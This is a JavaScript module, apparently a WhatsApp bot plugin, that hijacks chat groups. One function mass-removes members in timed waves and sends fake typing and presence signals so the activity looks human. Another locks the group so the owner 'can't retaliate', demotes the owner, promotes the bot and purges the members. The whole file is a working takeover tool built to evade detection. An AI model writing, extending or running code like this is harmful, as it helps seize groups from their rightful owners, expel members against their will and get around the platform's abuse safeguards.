'use strict'
// gchijack-safe.js — wave-purge hijack with humanization + cooldown
const fs = require('fs-extra')
const path = require('path')

const SAFE_PATH = path.join(process.cwd(), 'hijack-safe.json')
const COOLDOWN_PATH = path.join(process.cwd(), 'hijack-cooldown.json')

function _load(p) { try { return fs.readJsonSync(p) || {} } catch { return {} } }
function _save(p, d) { try { fs.writeJsonSync(p, d, { spaces: 2 }) } catch {} }
function norm(x) { return String(x || '').split('@')[0].split(':')[0] }
function rand(a, b) { return Math.floor(Math.random() * (b - a) + a) }

async function _presence(sock, jid) {
  try { await sock.sendPresenceUpdate('unavailable', jid) } catch {}
}

// Global cooldown per bot session — one hijack per 30min per session
function _checkCooldown(sessionKey) {
  const d = _load(COOLDOWN_PATH)
  const last = d[sessionKey] || 0
  const gap = 30 * 60 * 1000
  if (Date.now() - last < gap) {
    return { ok: false, waitMs: gap - (Date.now() - last) }
  }
  return { ok: true }
}
function _setCooldown(sessionKey) {
  const d = _load(COOLDOWN_PATH)
  d[sessionKey] = Date.now()
  _save(COOLDOWN_PATH, d)
}

async function safeHijack(sock, jid, opts = {}) {
  const sessionKey = norm(sock.user?.id)
  const cd = _checkCooldown(sessionKey)
  if (!cd.ok) return { error: 'cooldown', waitMs: cd.waitMs }

  const meta = await sock.groupMetadata(jid)
  const botId = norm(sock.user?.id)
  const ownerId = norm(meta.owner || meta.subjectOwner || '')
  const keep = new Set([botId, ownerId])
  const targets = (meta.participants || [])
    .map(p => p.id)
    .filter(id => !keep.has(norm(id)))

  const waves = []
  const WAVE = opts.waveSize || 4
  for (let i = 0; i < targets.length; i += WAVE) {
    waves.push(targets.slice(i, i + WAVE))
  }

  const removed = [], errors = []
  for (let w = 0; w < waves.length; w++) {
    // random presence before each wave (mimics active admin browsing)
    try { await sock.sendPresenceUpdate('available', jid) } catch {}
    await new Promise(r => setTimeout(r, rand(2000, 4000)))
    try { await sock.sendPresenceUpdate('composing', jid) } catch {}
    await new Promise(r => setTimeout(r, rand(1000, 2000)))
    try { await sock.sendPresenceUpdate('paused', jid) } catch {}

    for (const id of waves[w]) {
      try {
        await sock.groupParticipantsUpdate(jid, [id], 'remove')
        removed.push(id)
        await new Promise(r => setTimeout(r, rand(1500, 4000)))
      } catch (e) { errors.push({ id, err: e.message }) }
    }
    await _presence(sock, jid)
    if (w < waves.length - 1) {
      // 45-90s between waves
      await new Promise(r => setTimeout(r, rand(45000, 90000)))
    }
  }

  _setCooldown(sessionKey)
  const h = _load(SAFE_PATH)
  h[jid] = {
    type: 'safe-hijack', removed: removed.length, errors: errors.length,
    completedAt: Date.now(), waves: waves.length
  }
  _save(SAFE_PATH, h)
  return { group: jid, removed, errors, waves: waves.length }
}

// For .steal — staggered, admin-op isolation
async function safeSteal(sock, jid, opts = {}) {
  const sessionKey = norm(sock.user?.id)
  const cd = _checkCooldown(sessionKey)
  if (!cd.ok) return { error: 'cooldown', waitMs: cd.waitMs }

  const meta = await sock.groupMetadata(jid)
  const meId = sock.user?.id
  const ownerId = meta.owner || meta.subjectOwner
  const steps = []

  // Step 1: lock group first so owner can't retaliate in chat
  try { await sock.groupSettingUpdate(jid, 'announcement'); steps.push('announcement_on') } catch (_) {}
  await new Promise(r => setTimeout(r, rand(8000, 14000)))

  // Step 2: lock edit settings
  try { await sock.groupSettingUpdate(jid, 'locked'); steps.push('edit_lock') } catch (_) {}
  await new Promise(r => setTimeout(r, rand(8000, 14000)))

  // Step 3: demote old owner (if admin)
  if (ownerId) {
    try {
      await sock.groupParticipantsUpdate(jid, [ownerId], 'demote')
      steps.push('demoted_owner')
    } catch (e) { steps.push('demote_failed:' + e.message) }
    await new Promise(r => setTimeout(r, rand(15000, 25000)))
  }

  // Step 4: promote self
  try {
    await sock.groupParticipantsUpdate(jid, [meId], 'promote')
    steps.push('promoted_self')
  } catch (e) { steps.push('promote_failed:' + e.message) }
  await new Promise(r => setTimeout(r, rand(15000, 25000)))

  // Step 5: optional — purge in waves via safeHijack logic
  let removed = 0
  if (opts.purge !== false) {
    const r = await safeHijack(sock, jid, { waveSize: 4 })
    removed = (r.removed || []).length
  }

  const h = _load(SAFE_PATH)
  h[jid] = { type: 'safe-steal', steps, previousOwner: ownerId, removed, completedAt: Date.now() }
  _save(SAFE_PATH, h)
  return { group: jid, steps, removed, previousOwner: ownerId }
}

module.exports = { safeHijack, safeSteal, _checkCooldown }
